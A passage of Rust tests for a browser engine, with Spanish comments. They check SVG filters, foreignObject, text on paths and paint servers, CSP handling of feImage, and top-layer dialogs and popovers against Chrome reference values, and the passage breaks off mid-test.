    assert_eq!(at(&raster(&t.paint(), W, H), 49), (134, 0, 121));
    t.js("c.setAttribute('edgeMode', 'duplicate'); 0");
    assert_eq!(at(&raster(&t.paint(), W, H), 49), red);
}

/// Las dos luces con las tres fuentes, en los niveles de Chrome 159 salvo dos.
#[test]
fn svg_lighting_filters() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0;background:black'><svg width=100 height=100><filter id=f color-interpolation-filters=sRGB filterUnits=userSpaceOnUse x=0 y=0 width=100 height=100>\
         <feDiffuseLighting id=l surfaceScale=5><feDistantLight id=s azimuth=45 elevation=30 /></feDiffuseLighting></filter>\
         <g filter='url(#f)'><rect x=30 y=30 width=20 height=20 fill='rgb(200,40,40)'/><rect x=50 y=30 width=20 height=20 fill='rgb(0,0,255)' opacity=0.5 />\
         <rect x=40 y=50 width=20 height=20 fill='rgb(40,160,90)'/></g></svg>",
    );
    fn check(t: &mut Test, what: &str, want: &[(i32, i32, u8)]) {
        let px = raster(&t.paint(), W, H);
        for &(x, y, level) in want {
            let got = pixel(&px, W, x as _, y as _).0;
            assert!(got.abs_diff(level) <= 2, "{what} ({x}, {y}): {got} en vez de {level}");
        }
    }
    check(&mut t, "lejana", &[(20, 20, 128), (30, 30, 0), (31, 31, 128), (49, 49, 146), (69, 40, 192)]);
    t.js("s.setAttribute('elevation', '90'); 0");
    check(&mut t, "desde arriba", &[(20, 20, 255)]);
    let light = |name: &str, attrs: &str| {
        format!(
            "{{ const n = document.createElementNS('http://www.w3.org/2000/svg', '{name}'); for (const [k, v] of Object.entries({attrs})) n.setAttribute(k, v); l.replaceChildren(n) }} 0"
        )
    };
    t.js(&light("fePointLight", "{x: 40, y: 35, z: 20}"));
    check(&mut t, "punto", &[(20, 20, 162), (31, 31, 217), (49, 49, 32)]);
    t.js(&light("feSpotLight", "{x: 20, y: 20, z: 30, pointsAtX: 50, pointsAtY: 50, specularExponent: 4, limitingConeAngle: 30}"));
    check(&mut t, "foco", &[(20, 20, 0), (30, 30, 117), (31, 31, 159)]);
    // Especular blanca sobre negro: lo que se ve es su alfa.
    t.js("f.innerHTML = '<feSpecularLighting surfaceScale=\"5\" specularExponent=\"4\"><feDistantLight azimuth=\"45\" elevation=\"30\"/></feSpecularLighting>'; 0");
    check(&mut t, "especular", &[(20, 20, 143), (30, 30, 0)]);
    t.js("f.innerHTML = '<feDiffuseLighting/>'; 0");
    check(&mut t, "sin luz", &[(20, 20, 0), (31, 31, 0)]);
}

/// El HTML de un `<foreignObject>` se maqueta, se pinta entre sus hermanos, recibe el puntero y
/// responde a los guiones. La forma es la de los rotulos de mermaid: sin tamano, se mide y despues
/// se le pone. Los numeros son los de Chrome.
#[test]
fn svg_foreign_object_holds_html() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>body{margin:0}.l{display:table-cell;white-space:nowrap;background:lime}</style><body>\
         <svg id=s width=400 height=300 style='display:block'><g transform='translate(200,50)'><rect x=-60 y=-20 width=120 height=40 fill=red />\
         <g transform='translate(-40,-12)'><foreignObject id=f width=0 height=0><div id=d class=l><span id=p style='display:inline-block;width:80px;height:20px'></span></div></foreignObject></g></g>\
         <circle cx=170 cy=45 r=3 fill=blue /></svg>",
    );
    let rect = |t: &mut Test, id: &str| t.js(&format!("var r = {id}.getBoundingClientRect(); [r.x, r.y, r.width, r.height].join(' ')"));
    assert_eq!(rect(&mut t, "f"), "160 38 0 0");
    let size =
        t.js("var b = d.getBoundingClientRect(); f.setAttribute('width', b.width); f.setAttribute('height', b.height); b.width + ' ' + (b.height >= 20)");
    assert_eq!(size, "80 true");
    assert_eq!(rect(&mut t, "p"), "160 38 80 20");
    assert_eq!(
        t.js("var q = f.getBBox(), c = f.getBoundingClientRect(); [q.x, q.y, q.width, q.height >= 20, c.x, c.y, c.width].join(' ')"),
        "0 0 80 true 160 38 80"
    );
    assert_eq!(t.js("[d.offsetWidth, p.offsetWidth, getComputedStyle(f).display].join(' ')"), "80 80 block");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 165, 50), (0, 255, 0), "el HTML va encima del rectangulo");
    assert_eq!(pixel(&px, W, 170, 45), (0, 0, 255), "y debajo de su hermano siguiente");
    assert_eq!(pixel(&px, W, 250, 50), (255, 0, 0));
    let at = |t: &mut Test, x: u32, y: u32| t.js(&format!("var e = document.elementFromPoint({x}, {y}); e.id || e.localName"));
    assert_eq!((at(&mut t, 165, 45), at(&mut t, 170, 45), at(&mut t, 250, 50)), ("p".into(), "circle".into(), "rect".into()));
    // Recorta a su tamano: fuera no se pinta ni se pulsa.
    t.js("f.setAttribute('width', 30); f.setAttribute('height', 10); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 165, 44), pixel(&px, W, 200, 44), pixel(&px, W, 165, 55)), ((0, 255, 0), (255, 0, 0), (255, 0, 0)));
    assert_eq!((at(&mut t, 165, 44), at(&mut t, 200, 44)), ("p".into(), "rect".into()));
    // Donde el HTML no llega, el propio `<foreignObject>`.
    t.js("f.setAttribute('width', 100); f.setAttribute('height', 40); 0");
    assert_eq!((at(&mut t, 250, 50), at(&mut t, 170, 70)), ("f".into(), "f".into()));
    // Lo de dentro cambia, la opacidad la pone el SVG una sola vez, y sin el no queda nada.
    t.js("f.setAttribute('width', 100); f.setAttribute('height', 40); f.setAttribute('opacity', '0.5'); d.style.background = 'blue'; 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 230, 50), (127, 0, 128));
    t.js("f.removeAttribute('opacity'); f.style.opacity = 0.5; 0");
    assert_eq!(pixel(&raster(&t.paint(), W, H), W, 230, 50), (127, 0, 128));
    t.js("f.remove(); 0");
    assert_eq!(pixel(&raster(&t.paint(), W, H), W, 165, 50), (255, 0, 0));
}

/// Cambiar lo de dentro de un `<foreignObject>` coloca lo suyo: ni la pagina ni los demas.
#[test]
fn svg_foreign_object_changes_lay_out_their_own() {
    let mut t = Test::scripted();
    let cards: String = (0..100).map(|i| format!("<div><span>t{i}</span></div>")).collect();
    let labels: String = (0..100)
        .map(|i| format!("<foreignObject x={i} width=80 height=20><div style='display:table-cell'><span id=s{i}>a</span></div></foreignObject>"))
        .collect();
    t.load(&format!("<!DOCTYPE html><body style='margin:0'><svg width=400 height=100 style='display:block'>{labels}</svg>{cards}"));
    t.paint();
    let laid = t.page.boxes_laid_out();
    assert_eq!(t.js("var before = s7.getBoundingClientRect().width; s7.textContent = 'abcabc'; s7.getBoundingClientRect().width > before"), "true");
    let spent = t.page.boxes_laid_out() - laid;
    assert!(spent < 20, "{spent}");
    let laid = t.page.boxes_laid_out();
    t.js("s7.style.color = 'red'; s7.offsetWidth");
    t.paint();
    assert_eq!(t.page.boxes_laid_out(), laid);
    // Desplazar la pagina no vuelve a convertir el SVG; lo seleccionado dentro, si.
    let converted = t.page.svg_conversions();
    for y in 1..8 {
        t.js(&format!("scrollTo(0, {y}); 0"));
        t.paint();
    }
    assert_eq!(t.page.svg_conversions(), converted);
    t.js("getSelection().selectAllChildren(s3); 0");
    t.paint();
    assert_eq!(t.page.svg_conversions(), converted + 1);
}

/// Con `viewBox`, giro y porcentajes; lo fijo de dentro es de su `<foreignObject>`; y lo que no se
/// dibuja donde esta o se repite con `<use>` sale sin ello. Anidar sin fin no cuelga.
#[test]
fn svg_foreign_object_transforms_and_limits() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100 viewBox='0 0 100 50' style='display:block'><g transform='rotate(10)'>\
         <foreignObject id=f x=10 y=5 width=50% height=20><div id=d style='width:100%;height:100%;background:red;position:relative'>\
         <div id=x style='position:fixed;left:2px;top:3px;width:4px;height:4px'></div></div></foreignObject></g></svg>",
    );
    let rect = |t: &mut Test, id: &str| t.js(&format!("var r = {id}.getBoundingClientRect(); [r.x, r.y, r.width, r.height].map(Math.round).join(' ')"));
    assert_eq!((rect(&mut t, "f"), rect(&mut t, "d")), ("11 13 105 57".into(), "11 13 105 57".into()));
    assert_eq!(rect(&mut t, "x"), "19 20 9 9");
    assert_eq!(t.js("[d.offsetWidth, d.clientHeight].join(' ')"), "50 20");
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100 style='display:block'><defs><g id=g><foreignObject width=50 height=50><div style='width:50px;height:50px;background:red'></div></foreignObject></g></defs>\
         <pattern id=q width=1 height=1><foreignObject width=50 height=50><div style='height:50px;background:red'></div></foreignObject></pattern>\
         <use href='#g' x=100 /><rect width=50 height=50 fill='url(#q)' /></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert!(!(0..200).any(|x| pixel(&px, W, x, 25) == (255, 0, 0)));
    assert_eq!(t.js("document.elementFromPoint(125, 25).localName"), "svg");
    // Lo seleccionado dentro se marca donde esta el texto.
    t.load(
        "<!DOCTYPE html><style>body{margin:0;font:20px/30px monospace}::selection{background:rgb(0,0,255);color:white}</style><body>\
         <svg width=200 height=100 style='display:block'><g transform='translate(100,40)'><foreignObject width=80 height=30><div id=d>MMMM</div></foreignObject></g></svg>",
    );
    t.js("getSelection().selectAllChildren(d); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!((pixel(&px, W, 101, 45), pixel(&px, W, 1, 45)), ((0, 0, 255), (255, 255, 255)));
    let mut deep = String::from("<div style='height:9px;background:red'></div>");
    for _ in 0..60 {
        deep = format!("<svg width=100 height=100><foreignObject width=100 height=100>{deep}</foreignObject></svg>");
    }
    t.load(&format!("<!DOCTYPE html><body style='margin:0'>{deep}"));
    t.paint();
    assert_eq!(t.js("var e = document.elementFromPoint(5, 5); e.localName"), "foreignObject");
}

/// El relleno de las letras con gradiente y patron, sobre la caja de todo el texto.
#[test]
fn svg_text_is_filled_with_paint_servers() {
    let mut t = Test::scripted();
    let count = |px: &[u8], x: std::ops::Range<u32>, want: (u8, u8, u8)| {
        x.flat_map(|x| (0..150).map(move |y| (x, y))).filter(|&(x, y)| pixel(px, W, x, y) == want).count()
    };
    let (red, blue) = ((255, 0, 0), (0, 0, 255));
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=300 height=200 style='font:bold 100px sans-serif'>\
         <linearGradient id=g><stop offset=0.5 stop-color=red /><stop offset=0.5 stop-color=blue /></linearGradient>\
         <pattern id=p width=10 height=10 patternUnits=userSpaceOnUse><rect width=10 height=5 fill=red /><rect y=5 width=10 height=5 fill=blue /></pattern>\
         <text id=a x=10 y=110 fill='url(#g)'><tspan>H</tspan><tspan>H</tspan></text></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert!(count(&px, 0..75, red) > 500 && count(&px, 0..75, blue) == 0);
    assert!(count(&px, 90..300, blue) > 500 && count(&px, 90..300, red) == 0);
    t.js("a.setAttribute('fill', 'url(#p)'); 0");
    let px = raster(&t.paint(), W, H);
    let (r, b) = (count(&px, 0..300, red), count(&px, 0..300, blue));
    assert!(r > 500 && b > 500, "{r} {b}");
    // Sin la pintura citada vale la de repuesto, y sin ella no se pinta.
    t.js("a.setAttribute('fill', 'url(#nada) red'); 0");
    assert!(count(&raster(&t.paint(), W, H), 0..300, red) > 1000);
    t.js("a.setAttribute('fill', 'url(#nada)'); 0");
    assert_eq!(count(&raster(&t.paint(), W, H), 0..300, red), 0);
    // Mas letras de las que caben en contornos: las que sobran van con el primer color.
    let long = "W".repeat(20_000);
    t.load(&format!(
        "<!DOCTYPE html><body style='margin:0'><svg width=300 height=200 style='font:20px sans-serif'><linearGradient id=g><stop offset=0 stop-color=red /></linearGradient>\
         <text y=50 fill='url(#g)'>{long}</text><text y=100 fill='url(#g)'>MMMM</text></svg>"
    ));
    let px = raster(&t.paint(), W, H);
    assert!(count(&px, 0..100, red) > 100);
    // Un emoji conserva sus colores, sea cual sea la pintura, tambien si solo se traza.
    let colors = |t: &mut Test, paint: &str| {
        t.load(&format!(
            "<!DOCTYPE html><body style='margin:0'><svg width=300 height=200 style='font:80px sans-serif'><linearGradient id=g><stop stop-color=red /></linearGradient>\
             <text x=10 y=100 {paint}>\u{1f600}</text></svg>"
        ));
        raster(&t.paint(), W, H)
    };
    let plain = colors(&mut t, "fill=black");
    assert!(plain.chunks(4).any(|p| p[2] > 200 && p[1] > 150 && p[0] < 120), "amarillo");
    assert_eq!(colors(&mut t, "fill='url(#g)'"), plain);
    assert_eq!(colors(&mut t, "fill=none stroke=red"), plain);
}

/// Un patron cuyo contenido es texto que se traza con el mismo patron no se repite sin fin: antes
/// el texto olvidaba la profundidad y el proceso se quedaba sin pila.
#[test]
fn svg_text_in_its_own_pattern_stops() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100 style='font:bold 40px sans-serif'>\
         <pattern id=p width=20 height=20 patternUnits=userSpaceOnUse><rect width=10 height=10 fill=red />\
         <text y=18 fill=none stroke='url(#p)' stroke-width=8>I</text></pattern>\
         <text x=10 y=60 fill=none stroke='url(#p)' stroke-width=12>WWW</text></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert!((0..150).any(|x| (0..80).any(|y| pixel(&px, W, x, y) == (255, 0, 0))));
}

/// El trazo de las letras de `<text>`, con su orden, su gradiente y sobre un trazado.
#[test]
fn svg_text_is_stroked() {
    let mut t = Test::scripted();
    // Cuantos pixeles de cada color hay en una franja.
    let count = |px: &[u8], x: std::ops::Range<u32>, want: fn((u8, u8, u8)) -> bool| {
        x.flat_map(|x| (0..150).map(move |y| (x, y))).filter(|&(x, y)| want(pixel(px, W, x, y))).count()
    };
    let red: fn((u8, u8, u8)) -> bool = |c| c == (255, 0, 0);
    let blue: fn((u8, u8, u8)) -> bool = |c| c == (0, 0, 255);
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=300 height=200 style='font:bold 100px sans-serif'>\
         <text id=a x=10 y=110 fill=none stroke=red stroke-width=4>HH</text></svg>",
    );
    let px = raster(&t.paint(), W, H);
    let alone = count(&px, 0..300, red);
    assert!(alone > 500, "{alone}");
    // Hueco: el centro del primer palo no lleva nada con `fill=none`.
    t.js("a.setAttribute('fill', 'blue'); 0");
    let px = raster(&t.paint(), W, H);
    let (over, filled) = (count(&px, 0..300, red), count(&px, 0..300, blue));
    assert!(over > 500 && filled > 500, "{over} {filled}");
    // Con el trazo debajo, el relleno tapa su mitad de dentro.
    t.js("a.setAttribute('paint-order', 'stroke'); 0");
    let px = raster(&t.paint(), W, H);
    assert!(count(&px, 0..300, red) < over && count(&px, 0..300, blue) > filled);
    t.js("a.setAttribute('stroke', 'none'); a.removeAttribute('paint-order'); 0");
    assert_eq!(count(&raster(&t.paint(), W, H), 0..300, red), 0);
    // El gradiente se mide sobre la caja de todo el texto, no sobre la de cada tramo.
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=300 height=200 style='font:bold 100px sans-serif'>\
         <linearGradient id=g><stop offset=0.5 stop-color=red /><stop offset=0.5 stop-color=blue /></linearGradient>\
         <text x=10 y=110 fill=none stroke='url(#g)' stroke-width=4><tspan>H</tspan><tspan>H</tspan></text></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert!(count(&px, 0..75, red) > 200 && count(&px, 0..75, blue) == 0);
    assert!(count(&px, 90..300, blue) > 200 && count(&px, 90..300, red) == 0);
    // Sobre un trazado que baja, las letras trazadas van tumbadas con el.
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=300 height=300 style='font:bold 40px sans-serif'><path id=v d='M100 0 V300' fill=none />\
         <text fill=none stroke=red stroke-width=2><textPath href='#v'>HHHH</textPath></text></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert!(count(&px, 100..140, red) > 100 && count(&px, 0..95, red) == 0);
    // Muchisimas letras trazadas: el tope corta el trazo, sin fallar.
    let long = "W".repeat(20_000);
    t.load(&format!("<!DOCTYPE html><body><svg width=300 height=100><text y=50 stroke=red stroke-dasharray='1 1' stroke-width=9>{long}</text></svg>"));
    t.paint();
}

/// `<textPath>` coloca, mide y pinta como Chrome 159 (`tpath.js`), en anchos de la propia letra.
#[test]
fn svg_text_on_a_path() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg id=s width=400 height=300 style='font:20px monospace'><defs><path id=h d='M10 100 H210'/><path id=v d='M50 10 V210'/>\
         <path id=c d='M0 0 H100' transform='scale(2)' pathLength=50 /><path id=short d='M10 20 H40'/></defs>\
         <text id=a><textPath href='#h'>abcd</textPath></text><text id=b><textPath href='#v' startOffset=20>abcd</textPath></text>\
         <text id=r><textPath href='#h' side=right>abcd</textPath></text><text id=p><textPath href='#c' startOffset=10>ab</textPath></text>\
         <text id=o><textPath href='#nada' path='M0 50 H100'>ab</textPath></text><text id=x y=9><textPath href='#h' x=5>ab<tspan x=100 y=7>cd</tspan></textPath>ef</text>\
         <text id=l><textPath href='#short'>abcdef</textPath>gh</text><text id=n><tspan><textPath href='#h'>ab</textPath></tspan>ef</text><text id=y x=5 y=7><textPath href='#h' x=30>ab</textPath></text></svg>\
         <script>const a0 = a.getComputedTextLength() / 4;\
         const at = (e, k) => { const p = e.getStartPositionOfChar(k); return [Math.round(p.x), Math.round(p.y), Math.round(e.getRotationOfChar(k))].join(); };\
         const w = n => Math.round(n * a0);</script>",
    );
    let both = |t: &mut Test, got: &str, want: &str| assert_eq!(t.js(got), t.js(want), "{got}");
    both(&mut t, "at(a, 0) + ' ' + at(a, 2)", "'10,100,0 ' + (10 + w(2)) + ',100,0'");
    both(&mut t, "at(b, 0) + ' ' + at(b, 2)", "'50,30,90 50,' + (30 + w(2)) + ',90'");
    both(&mut t, "at(r, 0) + ' ' + at(r, 2)", "'210,100,180 ' + (210 - w(2)) + ',100,180'");
    both(&mut t, "at(p, 0)", "'40,0,0'");
    both(&mut t, "at(o, 0)", "'0,50,0'");
    both(&mut t, "[at(x, 0), at(x, 2), at(x, 4)].join(' ')", "'10,100,0 110,100,0 210,100,0'");
    both(&mut t, "[at(l, 0), at(l, 5), at(l, 6), l.getNumberOfChars()].join(' ')", "'10,20,0 0,0,0 40,20,0 8'");
    both(&mut t, "n.getNumberOfChars()", "2");
    // La `x` del `<text>` corre el texto por el trazado; la del propio `<textPath>` y la `y`, no.
    both(&mut t, "at(y, 0)", "'15,100,0'");
    // La caja de un texto que baja es la de uno tumbado, puesta de pie.
    both(&mut t, "[Math.round(b.getBBox().height), b.getBBox().width > 15].join()", "[w(4), true].join()");
    let inked = |px: &[u8], x0: i32, y0: i32| {
        (x0..x0 + 30).flat_map(|x| (y0..y0 + 30).map(move |y| (x, y))).any(|(x, y)| pixel(px, W, x as _, y as _) != (255, 255, 255))
    };
    t.load("<!DOCTYPE html><body style='margin:0'><svg width=300 height=300 style='font:20px monospace'><path id=v d='M50 10 V290' fill=none /><text><textPath id=tp href='#v'>MM</textPath></text></svg>");
    let px = raster(&t.paint(), W, H);
    assert!(inked(&px, 45, 10) && !inked(&px, 45, 110));
    t.js("tp.setAttribute('startOffset', '100'); 0");
    let px = raster(&t.paint(), W, H);
    assert!(!inked(&px, 45, 10) && inked(&px, 45, 110));
    // Cambiar el trazado citado lo vuelve a colocar y a pintar.
    t.js("v.setAttribute('d', 'M150 10 V290'); 0");
    let px = raster(&t.paint(), W, H);
    assert!(inked(&px, 145, 110) && !inked(&px, 45, 110));
    // Sin longitud o sin trazado al que seguir no se pinta nada, y las letras siguen contando.
    for change in ["v.setAttribute('d', 'M150 10')", "v.setAttribute('d', '')", "v.remove()"] {
        t.js(change);
        let px = raster(&t.paint(), W, H);
        assert!(!inked(&px, 145, 110), "{change}");
        assert_eq!(
            t.js("{ const t = tp.parentNode, p = t.getStartPositionOfChar(1); [t.getNumberOfChars(), p.x, p.y, t.getComputedTextLength() > 0].join() }"),
            "2,0,0,true"
        );
    }
    // Con la vista muy ampliada las letras siguen sobre la curva, no sobre sus cuerdas.
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg viewBox='0 0 4 4' width=400 height=400 style='font:0.15px monospace'><path id=h d='M1 2 A1 1 0 0 1 3 2' fill=none />\
         <text id=a><textPath href='#h'>abcdefghijklmnopqrstuvwxyz</textPath></text><text id=e><textPath href='#h'>\u{1f600}ffi</textPath></text></svg>",
    );
    assert_eq!(
        t.js("let far = 0, lost = 0; for (let i = 0; i < a.getNumberOfChars(); i++) { const p = a.getStartPositionOfChar(i), q = a.getEndPositionOfChar(i);\
              far = Math.max(far, Math.abs(Math.hypot((p.x + q.x) / 2 - 2, (p.y + q.y) / 2 - 2) - 1));\
              const b = a.getExtentOfChar(i), m = a.ownerSVGElement.createSVGPoint(); m.x = b.x + b.width / 2; m.y = b.y + b.height / 2;\
              if (a.getCharNumAtPosition(m) < 0) lost++; } [far < 0.002, lost].join()"),
        "true,0"
    );
    // Un par sustituto es un solo glifo: sus dos unidades miden lo mismo y giran igual.
    assert_eq!(
        t.js("const s = k => { const p = e.getStartPositionOfChar(k); return [p.x, p.y, e.getRotationOfChar(k)].join(); }; [e.getNumberOfChars(), s(0) === s(1), s(1) !== s(2)].join()"),
        "5,true,true"
    );
}

/// La imagen de un `feImage` se pide con las reglas de las imagenes: `img-src` la puede negar.
#[test]
fn svg_filter_images_obey_the_policy() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/azul.png", "image/png", png(4, 4, [0, 0, 255, 255]));
    t.load(
        "<!DOCTYPE html><meta http-equiv=Content-Security-Policy content=\"img-src 'none'\"><body style='margin:0'><svg width=100 height=100>\
         <filter id=c><feImage href=azul.png /></filter><rect width=40 height=40 filter='url(#c)' /></svg>",
    );
    t.settle();
    assert_eq!(pixel(&raster(&t.paint(), W, H), W, 20, 20), (255, 255, 255));
    assert!(t.host.requests.iter().all(|r| !r.1.url.ends_with("azul.png")));
}

/// Un elemento citado por `feImage` cuyo filtro trae otra imagen: la lista llega entera al otro
/// proceso, y si la imagen es de otro origen un desplazamiento no lo usa de mapa.
#[test]
fn svg_filter_image_of_a_filtered_element() {
    for (from, moved) in [("https://example.test/dir/rojo.png", true), ("https://otro.test/rojo.png", false)] {
        let mut t = Test::scripted();
        t.resource(from, "image/png", png(4, 4, [255, 0, 0, 255]));
        t.load(&format!(
            "<!DOCTYPE html><body style='margin:0'><svg width=100 height=100 color-interpolation-filters=sRGB>\
             <filter id=inner x=0 y=0 width=1 height=1><feImage href='{from}' preserveAspectRatio=none /></filter>\
             <defs><rect id=e width=20 height=20 filter='url(#inner)' /></defs>\
             <filter id=outer filterUnits=userSpaceOnUse x=0 y=0 width=100 height=100><feImage href='#e' x=40 y=40 result=map />\
             <feDisplacementMap in=SourceGraphic in2=map scale=40 xChannelSelector=R yChannelSelector=G /></filter>\
             <rect width=30 height=30 fill='#008000' filter='url(#outer)' /></svg>"
        ));
        t.settle();
        let list = t.paint();
        let sent = sillar_gfx::codec::decode(&sillar_gfx::codec::encode(&list), &|_| None);
        assert!(sent.is_ok(), "{:?}", sent.err());
        // Fuera del mapa se lee 20 mas arriba a la izquierda: en (15, 15) ya no hay nada.
        assert_eq!(pixel(&raster(&list, W, H), W, 15, 15) == (0, 128, 0), !moved, "{from}");
    }
}

/// Un `M` sin nada detras no entra en la caja, como en Chrome 159, salvo que no haya otra cosa.
#[test]
fn svg_bounding_box_leaves_out_lone_moves() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><svg width=300 height=200><path id=p /><g id=g><path id=q /><rect x=100 y=100 width=5 height=5 /></g></svg>");
    for (d, alone, grouped) in [
        ("M0 0 L10 0 M50 50", "0,0,10,0", "0,0,105,105"),
        ("M5 5", "5,5,0,0", "5,5,100,100"),
        ("M5 5 M20 30", "20,30,0,0", "20,30,85,75"),
        ("M5 5 M20 20 L30 30", "20,20,10,10", "20,20,85,85"),
        ("M0 0 L10 10 Z M50 50 Z", "0,0,50,50", "0,0,105,105"),
        ("M50 50 M0 0 L10 10", "0,0,10,10", "0,0,105,105"),
        ("M7 7 Z", "7,7,0,0", "7,7,98,98"),
        ("", "0,0,0,0", "100,100,5,5"),
    ] {
        let box_ = "const box = e => { const b = e.getBBox(); return [b.x, b.y, b.width, b.height].join(); };";
        let got = t.js(&format!("{{ {box_} p.setAttribute('d', '{d}'); q.setAttribute('d', '{d}'); box(p) + ' ' + box(g) }}"));
        assert_eq!(got, format!("{alone} {grouped}"), "{d}");
    }
}

/// `<switch>` dibuja el primer hijo que pasa `systemLanguage` y `requiredExtensions`, y lo que no
/// las pasa no se dibuja, ni se mide ni se pulsa, como en Chrome 159.
#[test]
fn svg_conditional_processing() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><svg width=200 height=100><switch id=w><rect id=a width=20 height=20 fill=red systemLanguage=zz />\
         <rect id=b width=30 height=20 fill=blue systemLanguage='zz, ES-xx' /><rect id=c width=40 height=20 fill=red /></switch>\
         <rect id=d y=40 width=20 height=20 fill=red requiredExtensions=x /><rect id=e x=30 y=40 width=20 height=20 fill=blue \
         requiredExtensions='http://www.w3.org/1999/xhtml' /></svg>",
    );
    let px = raster(&t.paint(), W, H);
    assert_eq!(
        (pixel(&px, W, 10, 10), pixel(&px, W, 35, 10), pixel(&px, W, 10, 50), pixel(&px, W, 40, 50)),
        ((0, 0, 255), (255, 255, 255), (255, 255, 255), (0, 0, 255))
    );
    let r = t.js("[w.getBBox().width, a.getBBox().width, document.elementFromPoint(5, 5).id, document.elementFromPoint(5, 45).id, d.isPointInFill({ x: 5, y: 45 })].join()");
    assert_eq!(r, "30,0,b,,false");
    // Cambiar la lista desde un guion repinta.
    t.js("b.systemLanguage.initialize('zz'); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 35, 10), (255, 0, 0));
}

#[test]
fn modal_dialogs_paint_in_the_top_layer() {
    // Como el aviso de donaciones de Wikipedia: un dialogo modal con `position: absolute`
    // dentro de un contexto de apilamiento, seguido de contenido posicionado. En la capa
    // superior se coloca contra el bloque contenedor inicial y tapa todo lo demas.
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><div style='position:relative;z-index:0'>\
         <div style='margin-left:300px'><dialog id=d style='position:absolute;left:0;right:0;top:20px;width:200px;height:100px;margin:0 auto;padding:0;border:0;background:#f00'>hola</dialog></div>\
         <div style='position:relative;z-index:5;height:300px;background:#0f0'></div></div>",
    );
    t.js("document.getElementById('d').show(); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 400, 60), (0, 255, 0), "sin modal no esta en la capa superior");
    t.js("const d = document.getElementById('d'); d.close(); d.showModal(); 0");
    let px = raster(&t.paint(), W, H);
    // Centrado en la ventana (bloque contenedor inicial), no en su contenedor desplazado.
    assert_eq!(pixel(&px, W, 400, 60), (255, 0, 0), "el modal tapa el contenido con z-index");
    assert_eq!(pixel(&px, W, 310, 60), (255, 0, 0));
    assert_eq!(t.js("getComputedStyle(d).position"), "absolute");
    t.js("d.close(); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 400, 60), (0, 255, 0));
}

#[test]
fn open_popovers_show_in_the_top_layer() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><div style='position:relative;z-index:0'>\
         <div id=p popover style='width:200px;height:100px;padding:0;border:0;background:#f00'>hola</div>\
         <div style='position:relative;z-index:5;height:600px;background:#0f0'></div></div>",
    );
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 400, 300), (0, 255, 0), "cerrado no se ve");
    t.js("document.getElementById('p').showPopover(); 0");
    let px = raster(&t.paint(), W, H);
    // `inset: 0; margin: auto` en la ventana: centrado.
    assert_eq!(pixel(&px, W, 400, 300), (255, 0, 0), "abierto, encima de todo");
    t.js("document.getElementById('p').hidePopover(); 0");
    let px = raster(&t.paint(), W, H);
    assert_eq!(pixel(&px, W, 400, 300), (0, 255, 0));
}

/// En la capa superior queda encima el ultimo que entro, tambien si varios cambian en la misma
/// tarea o uno se cierra y se vuelve a abrir en ella.
#[test]
fn the_last_one_to_enter_the_top_layer_is_painted_on_top() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>[popover],dialog{margin:0;inset:0;width:200px;height:100px;padding:0;border:0}#a{background:#f00}#b{background:#0f0}
         #c{background:#00f}</style><body><div id=a popover=manual></div><div id=b popover=manual></div><dialog id=c></dialog>",
    );
    let mut top = |js: &str| {
        t.js(&format!("{js}; 0"));
        pixel(&raster(&t.paint(), W, H), W, 50, 50)
    };
    assert_eq!(top("b.showPopover(); a.showPopover()"), (255, 0, 0));
    // El primero que cambia es `a`, pero el ultimo que entra es `b`.
    assert_eq!(top("a.hidePopover(); b.hidePopover(); a.showPopover(); b.showPopover()"), (0, 255, 0));
    assert_eq!(top("a.hidePopover(); a.showPopover()"), (255, 0, 0));
    assert_eq!(top("c.showModal(); b.hidePopover(); b.showPopover()"), (0, 255, 0));
    assert_eq!(top("c.close(); c.showModal()"), (0, 0, 255));
}

/// Una pagina que no se ve (pestana de fondo, marco oculto) con un `requestAnimationFrame`
/// pendiente no pide que la despierten enseguida una y otra vez: no tiene fotogramas.
#[test]
fn a_hidden_page_with_pending_frames_does_not_spin() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>function f() { requestAnimationFrame(f); } f(); requestIdleCallback(() => {});</script>");
    t.tick(50);
    t.page.set_visible(&mut t.host, false);
    let now = t.now;
    let mut immediate = 0;
    for i in 0..20 {
        let at = now + std::time::Duration::from_millis(i * 20);
        if t.page.tick(&mut t.host, at).is_some_and(|next| next <= at + std::time::Duration::from_millis(1)) {
            immediate += 1;
        }
    }
    assert_eq!(immediate, 0, "despertares inmediatos sin verse");
    // Al volver a verse, los fotogramas siguen.
    t.page.set_visible(&mut t.host, true);
